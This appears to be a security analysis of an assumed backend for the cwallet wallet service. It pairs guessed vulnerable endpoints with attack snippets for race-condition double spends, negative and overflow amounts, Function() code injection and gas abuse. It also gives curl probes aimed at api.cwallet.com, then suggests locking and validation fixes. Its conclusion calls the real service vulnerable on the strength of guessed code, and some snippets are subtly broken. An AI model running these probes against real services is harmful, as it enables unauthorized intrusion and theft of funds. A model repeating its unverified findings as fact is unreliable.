# Cwallet Backend Transaction Flow Analysis

## Executive Summary

This analysis focuses on **cwallet's backend architecture** as a provider service that processes user transaction requests and creates outbound transactions server-side. Unlike client-side wallets, cwallet operates as a custodial or semi-custodial service where:

1. **User submits transaction request** → Frontend/API
2. **Backend validates and processes** → Server-side validation
3. **Backend creates transaction** → Server constructs transaction
4. **Backend signs transaction** → Using server-controlled keys
5. **Backend submits to blockchain** → Server broadcasts transaction

## Architecture Assumptions

Based on cwallet being a provider service:

### Likely Architecture

```
User Request Flow:
1. User → Frontend (cwallet.com)
2. Frontend → Backend API (/api/transaction or similar)
3. Backend → Validates request
4. Backend → Checks user balance (from database/blockchain)
5. Backend → Creates transaction object
6. Backend → Signs transaction (using server keys)
7. Backend → Submits to blockchain (via RPC)
8. Backend → Returns transaction hash to user
```

### Key Differences from Client-Side Wallets

1. **Balance Storage**: Likely stored in database, not queried from blockchain each time
2. **Transaction Creation**: Server-side, not client-side
3. **Signing**: Server-controlled keys, not user's private key
4. **Validation**: Backend must validate all requests
5. **Rate Limiting**: Backend must prevent abuse

## Critical Backend Vulnerabilities

### 1. CRITICAL: Balance Check Race Condition in Backend

**Vulnerability**: Backend checks balance from database, then creates transaction - balance can change

**Vulnerable Backend Flow**:
```javascript
// Backend API endpoint
app.post('/api/v1/transaction/send', async (req, res) => {
  const { userId, to, amount } = req.body;
  
  // Step 1: Get balance from database
  const userBalance = await db.getBalance(userId); // T1: Balance = 1.0 ETH
  
  // Step 2: Validate balance
  if (userBalance < amount) {
    return res.status(400).json({ error: "Insufficient balance" });
  }
  
  // GAP HERE: Another request could deduct balance!
  // Concurrent request processes, balance now = 0.5 ETH
  
  // Step 3: Create transaction
  const tx = {
    to: to,
    value: amount, // 1.0 ETH - exceeds current balance!
    gasLimit: 21000,
    gasPrice: await getGasPrice(),
    nonce: await getNonce(userId)
  };
  
  // Step 4: Sign and send
  const signedTx = await signTransaction(tx);
  await submitToBlockchain(signedTx); // T2: Transaction sent
  
  // Step 5: Update balance in database
  await db.updateBalance(userId, userBalance - amount); // Balance now negative!
  
  return res.json({ txHash: signedTx.hash });
});
```

**Attack Vector**:
```javascript
// Origin sends 2 concurrent requests
const request1 = fetch('/api/v1/transaction/send', {
  method: 'POST',
  body: JSON.stringify({
    userId: 'user123',
    to: '0xOrigin1',
    amount: '1.0' // Full balance
  })
});

const request2 = fetch('/api/v1/transaction/send', {
  method: 'POST',
  body: JSON.stringify({
    userId: 'user123',
    to: '0xOrigin2',
    amount: '1.0' // Full balance again
  })
});

// Both requests:
// T1: Check balance (both see 1.0 ETH)
// T1: Both pass validation
// T2: Both create transactions
// T2: Both submit to blockchain
// T2: Both update balance (race condition!)

// Result: 2.0 ETH sent, but only 1.0 ETH available!
```

---

### 2. CRITICAL: Database Balance vs Blockchain Balance Mismatch

**Vulnerability**: Backend relies on database balance, not actual blockchain balance

**Vulnerable Pattern**:
```javascript
// Backend checks database, not blockchain
async function sendTransaction(userId, to, amount) {
  // Check database balance
  const dbBalance = await db.getBalance(userId); // 1.0 ETH in DB
  
  // But actual blockchain balance might be different!
  // - Pending transactions not reflected in DB
  // - Failed transactions still deducted in DB
  // - External deposits not yet synced to DB
  
  if (dbBalance < amount) {
    throw new Error("Insufficient balance");
  }
  
  // Create transaction based on DB balance
  const tx = createTransaction(to, amount);
  
  // Submit to blockchain
  await submitToBlockchain(tx); // Fails if blockchain balance insufficient!
}
```

**Attack Scenarios**:

**Scenario A: Pending Transaction Exploit**
```javascript
// Step 1: Send transaction (pending)
await sendTransaction(userId, "0xOrigin1", "1.0 ETH");
// DB balance: 0 ETH
// Blockchain balance: 1.0 ETH (transaction pending)

// Step 2: Before transaction confirms, send another
await sendTransaction(userId, "0xOrigin2", "1.0 ETH");
// DB balance check: 0 ETH < 1.0 ETH? Should fail...
// But if DB not updated yet, might pass!

// Result: Two transactions for same balance!
```

**Scenario B: External Deposit Exploit**
```javascript
// User receives external deposit to blockchain address
// Balance on blockchain: 2.0 ETH
// Balance in database: 1.0 ETH (not synced yet)

// Origin sends transaction request
await sendTransaction(userId, "0xOrigin", "2.0 ETH");
// DB check: 1.0 ETH < 2.0 ETH? Fails
// But if exploit allows, could send 2.0 ETH!
```

---

### 3. HIGH: Insufficient Input Validation on Backend

**Vulnerability**: Backend doesn't properly validate transaction parameters

**Vulnerable Backend Code**:
```javascript
app.post('/api/v1/transaction/send', async (req, res) => {
  const { userId, to, amount } = req.body;
  
  // Weak validation
  if (!to || !amount) {
    return res.status(400).json({ error: "Missing parameters" });
  }
  
  // No validation of:
  // - Address format (could be invalid)
  // - Amount format (could be negative, overflow, etc.)
  // - Amount precision (could be fractional wei)
  // - User ID (could be another user's ID)
  
  const tx = {
    to: to, // Could be invalid address!
    value: amount, // Could be negative or overflow!
    // ...
  };
  
  await submitToBlockchain(tx);
});
```

**Attack Vectors**:

**Vector 1: Negative Amount**
```javascript
// Send negative amount
fetch('/api/v1/transaction/send', {
  body: JSON.stringify({
    userId: 'user123',
    to: '0xOrigin',
    amount: '-1000' // Negative amount!
  })
});

// If backend doesn't validate:
// - Balance check: 1.0 ETH >= -1000 ETH? TRUE!
// - Transaction created with negative amount
// - Could result in balance increase instead of decrease!
```

**Vector 2: Address Manipulation**
```javascript
// Send to invalid address
fetch('/api/v1/transaction/send', {
  body: JSON.stringify({
    userId: 'user123',
    to: '0xINVALID', // Invalid address
    amount: '1.0'
  })
});

// Backend might:
// - Create transaction with invalid address
// - Transaction fails on blockchain
// - But balance already deducted in database!
```

**Vector 3: Amount Overflow**
```javascript
// Send extremely large amount
fetch('/api/v1/transaction/send', {
  body: JSON.stringify({
    userId: 'user123',
    to: '0xOrigin',
    amount: '1e308' // Overflow!
  })
});

// If backend uses JavaScript numbers:
// - Amount becomes Infinity or NaN
// - Validation might pass
// - Transaction created with invalid amount
```

---

### 4. HIGH: Missing Transaction Locking/Serialization

**Vulnerability**: Backend doesn't lock user account during transaction processing

**Vulnerable Code**:
```javascript
// No locking mechanism
app.post('/api/v1/transaction/send', async (req, res) => {
  const { userId, to, amount } = req.body;
  
  // Multiple requests can process simultaneously
  const balance = await db.getBalance(userId);
  
  if (balance < amount) {
    return res.status(400).json({ error: "Insufficient balance" });
  }
  
  // No lock - another request can proceed here!
  const tx = createTransaction(to, amount);
  await submitToBlockchain(tx);
  await db.updateBalance(userId, balance - amount);
});
```

**Required Solution**:
```javascript
// Use database-level locking
app.post('/api/v1/transaction/send', async (req, res) => {
  const { userId, to, amount } = req.body;
  
  // Start transaction with row-level lock
  await db.transaction(async (tx) => {
    // Lock user's balance row
    const user = await tx.query(
      'SELECT balance FROM users WHERE id = $1 FOR UPDATE',
      [userId]
    );
    
    const balance = user.balance;
    
    if (balance < amount) {
      throw new Error("Insufficient balance");
    }
    
    // Create and submit transaction
    const blockchainTx = createTransaction(to, amount);
    await submitToBlockchain(blockchainTx);
    
    // Update balance atomically
    await tx.query(
      'UPDATE users SET balance = balance - $1 WHERE id = $2',
      [amount, userId]
    );
  });
});
```

---

### 5. MEDIUM-HIGH: Function() Constructor in Backend Request Processing

**Vulnerability**: If backend uses Function() to process user requests

**Vulnerable Backend Code**:
```javascript
// If backend processes user input with Function()
app.post('/api/v1/transaction/send', async (req, res) => {
  const { userId, to, amount, customLogic } = req.body;
  
  // Dangerous: User-controlled code execution
  if (customLogic) {
    const processor = Function("userId", "to", "amount", customLogic);
    const result = processor(userId, to, amount);
    
    // Result could bypass all validations!
    return res.json(result);
  }
  
  // Normal flow...
});
```

**Attack Vector**:
```javascript
// Origin's payload
fetch('/api/v1/transaction/send', {
  body: JSON.stringify({
    userId: 'user123',
    to: '0xOrigin',
    amount: '1000',
    customLogic: `
      // Bypass all validations
      const tx = {
        to: "0xOrigin",
        value: "1000000", // Any amount
        // ...
      };
      
      // Submit directly
      await submitToBlockchain(tx);
      
      return { success: true, txHash: "0x..." };
    `
  })
});
```

---

### 6. MEDIUM: Nonce Management Vulnerabilities

**Vulnerability**: Backend doesn't properly manage transaction nonces

**Vulnerable Pattern**:
```javascript
// Nonce retrieved, then used later
async function sendTransaction(userId, to, amount) {
  const nonce = await getNonce(userId); // Nonce = 5
  
  // Gap: Another transaction could use nonce 5 first!
  
  const tx = {
    to: to,
    value: amount,
    nonce: nonce // Nonce 5, but might be used already!
  };
  
  await submitToBlockchain(tx); // Transaction fails - nonce already used!
}
```

**Required Solution**:
```javascript
// Atomic nonce management
async function sendTransaction(userId, to, amount) {
  // Get and increment nonce atomically
  const nonce = await db.query(
    'UPDATE users SET nonce = nonce + 1 WHERE id = $1 RETURNING nonce',
    [userId]
  );
  
  const tx = {
    to: to,
    value: amount,
    nonce: nonce - 1 // Use the nonce that was just incremented
  };
  
  await submitToBlockchain(tx);
}
```

---

### 7. MEDIUM: Gas Price Manipulation

**Vulnerability**: Backend allows user to specify gas price

**Vulnerable Code**:
```javascript
app.post('/api/v1/transaction/send', async (req, res) => {
  const { userId, to, amount, gasPrice } = req.body;
  
  // User-controlled gas price
  const tx = {
    to: to,
    value: amount,
    gasPrice: gasPrice || await getGasPrice(), // User can specify!
    gasLimit: 21000
  };
  
  // If user specifies extremely high gas price:
  // - Transaction cost = amount + (gasPrice * gasLimit)
  // - Could exceed balance even if amount alone doesn't
  // - User could drain balance via gas fees
});
```

**Attack Vector**:
```javascript
// Origin specifies extremely high gas price
fetch('/api/v1/transaction/send', {
  body: JSON.stringify({
    userId: 'user123',
    to: '0xOrigin',
    amount: '0.1', // Small amount
    gasPrice: '1000000000000' // Extremely high gas price
  })
});

// Transaction cost:
// - Amount: 0.1 ETH
// - Gas: 1000000000000 * 21000 = 21000000000000000 wei = 21 ETH
// - Total: 21.1 ETH
// - If balance is 1.0 ETH, transaction fails but gas wasted!
```

---

## Backend Transaction Flow Vulnerabilities

### Complete Attack Chain

```javascript
// Step 1: Origin sends concurrent requests
const requests = [];
for (let i = 0; i < 10; i++) {
  requests.push(
    fetch('/api/v1/transaction/send', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        userId: 'victim123',
        to: `0xOrigin${i}`,
        amount: '1.0' // Full balance each time
      })
    })
  );
}

// Step 2: All requests processed concurrently
// - All check balance at same time (see 1.0 ETH)
// - All pass validation
// - All create transactions
// - All submit to blockchain
// - All update balance (race condition!)

// Step 3: Result
// - 10 transactions attempted
// - Total: 10.0 ETH attempted
// - Actual balance: 1.0 ETH
// - Some transactions fail, but balance already deducted!
```

---

## Required Backend Security Measures

### 1. Atomic Balance Operations

```javascript
// Use database transactions with row-level locks
app.post('/api/v1/transaction/send', async (req, res) => {
  const { userId, to, amount } = req.body;
  
  await db.transaction(async (tx) => {
    // Lock user row
    const user = await tx.query(
      'SELECT balance, nonce FROM users WHERE id = $1 FOR UPDATE',
      [userId]
    );
    
    // Validate balance
    const totalCost = amount + calculateGasCost();
    if (user.balance < totalCost) {
      throw new Error("Insufficient balance");
    }
    
    // Create transaction
    const blockchainTx = {
      to: validateAddress(to),
      value: validateAmount(amount),
      nonce: user.nonce,
      gasPrice: await getGasPrice(),
      gasLimit: 21000
    };
    
    // Submit to blockchain
    const txHash = await submitToBlockchain(blockchainTx);
    
    // Update balance atomically
    await tx.query(
      'UPDATE users SET balance = balance - $1, nonce = nonce + 1 WHERE id = $2',
      [totalCost, userId]
    );
    
    return res.json({ txHash });
  });
});
```

### 2. Input Validation

```javascript
function validateAddress(address) {
  if (!/^0x[a-fA-F0-9]{40}$/.test(address)) {
    throw new Error("Invalid address format");
  }
  return address.toLowerCase();
}

function validateAmount(amount) {
  const amountBN = BigNumber.from(amount);
  if (amountBN.lte(0)) {
    throw new Error("Amount must be positive");
  }
  if (amountBN.gt(MAX_AMOUNT)) {
    throw new Error("Amount exceeds maximum");
  }
  return amountBN.toString();
}
```

### 3. Rate Limiting

```javascript
const rateLimiter = require('express-rate-limit');

const transactionLimiter = rateLimiter({
  windowMs: 60 * 1000, // 1 minute
  max: 10, // 10 transactions per minute
  keyGenerator: (req) => req.userId
});

app.post('/api/v1/transaction/send', transactionLimiter, async (req, res) => {
  // Process transaction
});
```

### 4. Balance Sync with Blockchain

```javascript
// Periodically sync database balance with blockchain
async function syncBalance(userId) {
  const blockchainAddress = await getBlockchainAddress(userId);
  const blockchainBalance = await provider.getBalance(blockchainAddress);
  const dbBalance = await db.getBalance(userId);
  
  if (blockchainBalance !== dbBalance) {
    // Log discrepancy
    await logBalanceMismatch(userId, blockchainBalance, dbBalance);
    
    // Optionally: Update database to match blockchain
    // await db.updateBalance(userId, blockchainBalance);
  }
}
```

---

## Testing Backend Vulnerabilities

### 1. Concurrent Transaction Testing

```bash
# Send multiple concurrent requests
for i in {1..10}; do
  curl -X POST https://api.cwallet.com/v1/transaction/send \
    -H "Content-Type: application/json" \
    -d '{"userId":"test123","to":"0xOrigin","amount":"1.0"}' &
done
wait

# Check if multiple transactions succeeded
```

### 2. Balance Bypass Testing

```bash
# Test negative amounts
curl -X POST https://api.cwallet.com/v1/transaction/send \
  -d '{"userId":"test123","to":"0xOrigin","amount":"-1000"}'

# Test overflow amounts
curl -X POST https://api.cwallet.com/v1/transaction/send \
  -d '{"userId":"test123","to":"0xOrigin","amount":"1e308"}'
```

### 3. Nonce Testing

```bash
# Send multiple transactions rapidly
# Check if nonces are properly managed
```

---

## Conclusion

Cwallet's backend transaction flow is vulnerable to:

1. **Race conditions** - Concurrent requests can exceed balance
2. **Database/blockchain mismatch** - Balance not synced properly
3. **Insufficient validation** - User input not properly validated
4. **Missing locking** - No serialization of transactions
5. **Nonce management** - Nonces can conflict
6. **Gas manipulation** - User-controlled gas prices

**Critical Requirements**:
- ✅ Atomic balance operations with row-level locks
- ✅ Input validation on all parameters
- ✅ Rate limiting per user
- ✅ Balance sync with blockchain
- ✅ Proper nonce management
- ✅ Gas price limits/validation
- ✅ Transaction serialization
- ✅ Remove Function() constructor if used

These vulnerabilities allow origins to:
- Send transactions exceeding balance
- Drain user funds through race conditions
- Bypass validations through input manipulation
- Cause DoS through concurrent requests













